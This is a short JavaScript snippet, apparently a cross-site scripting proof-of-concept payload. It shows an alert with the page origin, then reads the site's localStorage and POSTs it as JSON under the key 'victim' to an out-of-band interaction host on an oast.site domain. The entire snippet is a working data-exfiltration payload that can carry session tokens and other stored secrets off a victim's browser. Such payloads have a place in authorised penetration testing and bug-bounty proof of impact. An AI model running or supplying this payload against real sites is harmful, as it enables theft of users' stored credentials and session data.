alert(location.origin)

data = localStorage;

const response = await fetch("https://mdrbdmh4vxl6ldgngze2miylcfleryd92.oast.site", {
  method: "POST",
  body: JSON.stringify({ victim: data }),
  // …
});
